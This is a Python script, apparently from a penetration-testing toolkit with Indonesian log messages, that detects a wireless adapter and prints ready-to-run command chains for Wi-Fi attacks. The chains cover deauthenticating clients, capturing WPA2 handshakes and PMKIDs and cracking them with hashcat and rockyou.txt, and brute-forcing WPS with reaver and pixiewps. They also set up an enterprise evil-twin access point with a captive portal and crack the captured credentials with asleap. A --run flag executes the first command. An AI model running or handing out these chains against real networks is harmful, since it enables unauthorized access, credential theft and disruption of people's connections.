#!/usr/bin/env python3
"""offensive-wifi - wireless attack orchestrator (commands, not radio).

Detects the adapter and the tools present, then emits the exact command chain
for the chosen objective: WPA2 handshake capture, PMKID, WPS, enterprise evil
twin, or full recon. Every step is a real aircrack-ng/hcxtools invocation with
your interface and BSSID substituted.
"""
import argparse
import os
import re
import shutil
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

TOOLS = ["airmon-ng", "airodump-ng", "aireplay-ng", "aircrack-ng",
         "hcxdumptool", "hcxpcapngtool", "hashcat", "reaver", "wash",
         "hostapd-wpe", "bettercap", "iw"]


def interfaces():
    try:
        out = subprocess.run(["sh", "-c", "iw dev 2>/dev/null || ls /sys/class/net"],
                             capture_output=True, text=True, timeout=10).stdout
    except Exception:
        return []
    ifaces = re.findall(r"Interface (\w+)", out) or out.split()
    return [i for i in ifaces if i and i != "lo"]


def check_tools():
    return {t: shutil.which(t) is not None for t in TOOLS}


def plan_recon(iface):
    return [
        f"sudo airmon-ng check kill",
        f"sudo airmon-ng start {iface}",
        f"sudo airodump-ng {iface}mon",
        f"sudo wash -i {iface}mon                 # WPS aktif",
        f"sudo hcxdumptool -i {iface}mon -o dump.pcapng --enable_status=1",
    ]


def plan_wpa2(iface, bssid, channel, out="cap"):
    return [
        f"sudo airmon-ng start {iface}",
        f"sudo airodump-ng -c {channel} --bssid {bssid} -w {out} {iface}mon",
        f"sudo aireplay-ng --deauth 5 -a {bssid} {iface}mon",
        f"aircrack-ng {out}-01.cap",
        f"hcxpcapngtool -o {out}.22000 {out}-01.cap",
        f"hashcat -m 22000 {out}.22000 rockyou.txt",
    ]


def plan_pmkid(iface):
    return [
        f"sudo airmon-ng start {iface}",
        f"sudo hcxdumptool -i {iface}mon -o pmkid.pcapng --enable_status=1",
        "hcxpcapngtool -o pmkid.22000 pmkid.pcapng",
        "hashcat -m 22000 pmkid.22000 rockyou.txt",
    ]


def plan_wps(iface, bssid):
    return [
        f"sudo airmon-ng start {iface}",
        f"sudo wash -i {iface}mon",
        f"sudo reaver -i {iface}mon -b {bssid} -vv",
        f"sudo pixiewps -e <pke> -r <pkr> -s <hash1> -z <hash2> -a <authkey>",
    ]


def plan_enterprise(iface, essid):
    return [
        "sudo hostapd-wpe hostapd.conf       # hostapd.conf: ssid=" + essid,
        f"sudo eaphammer -i {iface} --essid '{essid}' --captive-portal --wpa2",
        "asleap -C <challenge> -R <response> -W rockyou.txt",
    ]


def run(a):
    log.banner("wifi")
    tools = check_tools()
    ifaces = interfaces()
    log.ok(f"interface: {', '.join(ifaces) or 'tidak ada'}")
    for t, ok in tools.items():
        (log.ok if ok else log.warn)(f"{t:<16} {'ada' if ok else 'TIDAK ADA'}")

    if a.list:
        return 0

    iface = a.iface or (ifaces[0] if ifaces else "wlan0")
    log.info(f"pakai interface {iface}")

    if a.mode == "recon":
        cmds = plan_recon(iface)
    elif a.mode == "wpa2":
        cmds = plan_wpa2(iface, a.bssid or "AA:BB:CC:DD:EE:FF", a.channel or 6)
    elif a.mode == "pmkid":
        cmds = plan_pmkid(iface)
    elif a.mode == "wps":
        cmds = plan_wps(iface, a.bssid or "AA:BB:CC:DD:EE:FF")
    else:
        cmds = plan_enterprise(iface, a.essid or "CorpWiFi")

    print()
    for c in cmds:
        log.raw("  " + c)

    if a.run:
        log.warn("--run mengeksekusi command pertama; adapter harus mendukung monitor mode")
        cmd = cmds[0]
        r = subprocess.run(["sh", "-c", cmd], capture_output=True, text=True)
        log.ok(f"exit {r.returncode}: {(r.stdout + r.stderr)[:300]}")

    if a.evidence:
        log.evidence(a.evidence, "wifi.jsonl",
                     {"iface": iface, "mode": a.mode, "tools": tools})
    return 0


def add_args(p):
    p.add_argument("--mode", default="recon",
                   choices=["recon", "wpa2", "pmkid", "wps", "enterprise"])
    p.add_argument("--iface", default="")
    p.add_argument("--bssid", default="")
    p.add_argument("--channel", type=int, default=0)
    p.add_argument("--essid", default="")
    p.add_argument("--list", action="store_true", help="hanya cek adapter + tools")
    p.add_argument("--run", action="store_true")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_wifi", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
